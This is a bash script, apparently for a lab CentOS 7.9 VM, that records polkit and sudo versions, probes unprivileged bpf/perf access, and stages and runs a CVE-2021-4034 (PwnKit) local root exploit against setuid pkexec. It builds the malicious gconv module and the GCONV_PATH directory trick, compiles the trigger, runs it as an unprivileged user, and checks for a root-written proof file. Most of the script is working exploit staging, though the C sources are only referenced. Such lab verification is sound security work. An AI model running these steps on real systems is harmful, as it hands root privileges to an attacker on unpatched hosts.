#!/bin/bash
# vm310_privesc.sh — run INSIDE the CentOS 7.9 (kernel 3.10.0-1160) VM as root.
# (A) unprivileged bpf()/perf_event_open surface as labuser
# (B) CVE-2021-4034 (PwnKit) against stock setuid /usr/bin/pkexec 0.112-26.el7 as labuser
# (C) sudo 1.8.23-10.el7 version record
echo "=== vm310_privesc begin $(date -u +%Y-%m-%dT%H:%M:%SZ) ==="
echo "--- versions"
uname -r
rpm -q polkit sudo glibc gcc
rpm -qi polkit 2>/dev/null | grep -E "^(Version|Release|Install Date)"
ls -la /usr/bin/pkexec /usr/bin/sudo /usr/lib/polkit-1/polkit-agent-helper-1

echo "--- [A] unprivileged bpf/perf probe (labuser)"
mkdir -p /tmp/probe
cp /root/bpf_probe.c /tmp/probe/
gcc -O2 -o /tmp/probe/bpf_probe /tmp/probe/bpf_probe.c 2>&1 && echo "build_ok" || echo "build_fail"
chmod 755 /tmp/probe/bpf_probe
runuser -u labuser -- /tmp/probe/bpf_probe 2>&1

echo "--- [B] CVE-2021-4034 PwnKit lab test as labuser"
rm -rf /tmp/pk
mkdir -p /tmp/pk
cd /tmp/pk || exit 1
cp /root/pwnkit_proof.c /root/exploit_main.c .
echo "module UTF-8// PWNKIT// pwnkit 1" > gconv-modules
mkdir -p "GCONV_PATH=."
gcc -Wall -shared -fPIC -o pwnkit.so pwnkit_proof.c 2>&1 && echo "so_build_ok"
gcc -Wall -o cve-2021-4034 exploit_main.c 2>&1 && echo "trigger_build_ok"
cp pwnkit.so "GCONV_PATH=./pwnkit.so:."
chown -R labuser:labuser /tmp/pk
rm -f /tmp/pwnkit_root.txt
runuser -u labuser -- sh -c 'cd /tmp/pk && ./cve-2021-4034' 2>&1
echo "exploit_rc=$?"
echo "## proof file /tmp/pwnkit_root.txt:"
cat /tmp/pwnkit_root.txt 2>&1
ls -la /tmp/pwnkit_root.txt 2>&1

echo "--- [C] sudo record (CVE-2021-3156 fix version is 1.8.23-10.el7_9.1)"
rpm -q sudo
echo "=== vm310_privesc end ==="
